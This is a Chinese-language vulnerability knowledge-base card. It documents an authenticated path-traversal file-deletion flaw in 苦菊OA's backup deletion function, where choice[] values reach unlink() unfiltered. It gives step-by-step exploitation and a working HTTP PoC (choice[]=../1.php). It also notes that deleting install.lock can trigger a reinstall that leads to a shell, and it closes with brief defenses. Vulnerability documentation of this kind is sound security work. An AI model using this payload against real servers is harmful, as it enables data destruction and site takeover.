---
id: web-php-oa-dbbackup-del-choice-traversal
title: 苦菊OA dbbackup.class.php del() 拼接 data_dir 未过滤 ../ 任意文件删除
type: scenario
domain: web
path: web/php
technique: concatenated-backup-dir-traversal-unlink
tags:
- php
- file-delete
- path-traversal
- unlink
- oa
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V895
  verified_at: '2026-11-17T08:21:03+08:00'
  notes: 已对照原文与 30 张图核对：图20-22 确认 /admin.php?ac=data&fileurl=mana&do=update 在 do=update 时 echo $dbbackup->del($_POST['choice'])，del() 对数组 foreach unlink($this->data_dir.$fn)、非数组再 unlink 一次，data_dir 默认 /data/db/ 且无 ../ 过滤；图23/24 在 db 目录外放 1.php，提交 choice[]=../1.php 返回『备份删除成功！』，图24 响应与原文 PoC 一致。删除 cache/install.lock 触发重装与原文一致；需后台 toa_auth 会话（PoC 带 Cookie），severity medium 合理。affected_versions 已按规则 --clear：原文『当前环境』的 V2019/PHPOA V4.0 仅为测试环境，非明确受影响版本区间。与 beescms 等后台 unlink 穿越卡为同技术不同产品实例，产品卡保留成立。
url: /docs/web/php/web-php-oa-dbbackup-del-choice-traversal/
draft: false
kb_aliases:
- dbbackup del 任意文件删除
- choice[]=../1.php
---

## 一句话结论

苦菊OA `/admin.php?ac=data&fileurl=mana&do=update` 调用 `dbbackup->del($_POST['choice'])`，`del()` 将 `$this->data_dir.$delfn` 直接交给 `unlink()`，未过滤 `../`，后台用户可跨目录删除任意文件（含 install.lock 以触发重装）。

## 原理

- `del($delfn)` 对数组逐个 `unlink($this->data_dir.$fn)`，非数组再删一次；`data_dir` 为 `/data/db/`，`$delfn` 来自 `choice[]`。
- `../` 在拼接后由文件系统解析，可逃出备份目录；没有 `basename`/`realpath` 校验。
- 删除 `cache/install.lock` 可让安装程序重新可访问，配合重装 getshell。

## 触发条件

- 持有后台会话；备份删除功能可达；Web 进程对目标文件有删除权限。

## 利用步骤

1. 后台备份页面抓包 `POST /admin.php?ac=data&fileurl=mana&do=update`。
2. `choice[]=../1.php`（或 `../cache/install.lock`）提交。
3. 响应「备份删除成功」，目标文件消失。

## PoC

```http
POST /admin.php?ac=data&fileurl=mana&do=update HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: toa_auth=<admin>

choice[]=../1.php&do=%E5%88%A0+%E9%99%A4
```

## 变体与关联

- 与 web-php-beescms-admin-ajax-del-pic-traversal-unlink 等「后台 unlink 拼接目录 + ../ 任意文件删除」为同一场景，仅产品与参数不同。

## 检测与防御

- `basename()`/realpath 校验；删除操作审计；关键文件只读。
